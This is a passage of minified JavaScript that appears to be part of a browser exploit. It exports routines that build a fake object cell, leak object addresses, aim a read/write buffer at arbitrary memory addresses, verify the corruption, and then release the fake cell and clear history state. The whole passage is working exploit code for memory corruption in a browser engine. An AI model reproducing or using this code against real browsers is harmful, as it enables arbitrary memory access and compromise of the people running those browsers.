if(liveCandidate===null)throw new Error("core.aim: carrier is no longer live");if(!plausibleAddress(address))throw new RangeError(`core.aim: implausible address ${address}`)
;aimCarrier(liveCandidate,address)},restore(){if(liveCandidate===null)throw new Error("core.restore: carrier is no longer live");restoreCarrier(liveCandidate)},get view(){return rwView},
windowBytes:RW_BUFFER_SIZE,holder:targetHolder,holderAddress:targetAddress,leakSlotOffset:LEAK_SLOT_OFFSET,leakSlotAddress:targetAddress+LEAK_SLOT_OFFSET,setLeakSlot(value){targetHolder.q2=value},
clearLeakSlot(){targetHolder.q2=markerObjectA},anchorObject:markerObjectA,anchorObjectAddress:markerAAddress,textarea:anchorElement,textareaAddress:anchorElementAddress,profile:profile,
attempts:attemptNumber,validate:plausibleAddress,hostAddress:hostAddress,fakeAddress:fakeAddress,assertHome(){if(liveCandidate===null||rwView===null||targetView===null||rwMirror===null)return false
;return rwView[0]===60&&rwMirror[0]===60&&targetView[0]===165}}}export function establishPrimitive(options){const opts=options||{}
;if(fakeReleased)return Promise.reject(new Error("core: the fake cell has been released to the real-cell pair -- "+"establishPrimitive cannot run again in this page"))
;if(running)return Promise.reject(new Error("core: already running"))
;if(typeof BigInt!=="function"||typeof MessageChannel!=="function"||typeof Symbol!=="function"||typeof history==="undefined"||typeof history.replaceState!=="function")return Promise.reject(new Error("core: unsupported browser"))
;onEvent=typeof opts.onEvent==="function"?opts.onEvent:null;criticalBarrier=typeof opts.beforeCriticalLoad==="function"?opts.beforeCriticalLoad:defaultCriticalBarrier
;if(criticalBarrier===defaultCriticalBarrier)ensureBarrierNode();attemptCeiling=typeof opts.maxAttempts==="number"&&opts.maxAttempts>0?opts.maxAttempts:0;running=true;stopped=false;attemptNumber=1
;try{sessionStorage.removeItem(attemptKey)}catch{}return new Promise((resolve,reject)=>{settleResolve=resolve;settleReject=reject;startAttempt()})}export function currentCarrier(){
return liveCandidate===null?null:buildCarrier()}
const RELEASED_BINDINGS=["liveCandidate","fakeHost","lengthWord","getterCarrier","leakedScope","preparedSymbolObject","capturedString","capturedWords","predecessorWords","outerGraph","fillerGraph","referenceTarget","keepAlive"]
;export function releaseFakeCell(){const report={released:RELEASED_BINDINGS.slice(),alreadyReleased:fakeReleased,hostAddress:hostAddress,fakeAddress:fakeAddress,historyCleared:false}
;if(fakeReleased)return report;liveCandidate=null;fakeHost=null;lengthWord=null;getterCarrier=null;leakedScope=null;preparedSymbolObject=null;capturedString=null;capturedWords=null
;predecessorWords=null;outerGraph=null;fillerGraph=null;referenceTarget=null;keepAlive=null;try{history.replaceState(null,"");report.historyCleared=history.state===null}catch(_){}fakeReleased=true
;stopped=true;running=false;retryScheduled=false;return report}export function fakeCellReleased(){return fakeReleased}export function carrierHeaderCopy(){return rwHeader.slice(0,CELL_BYTES)}
export function carrierHomeVector(){return rwOriginalVector}export{profile,aimCarrier,restoreCarrier,plausibleAddress,plausibleCell};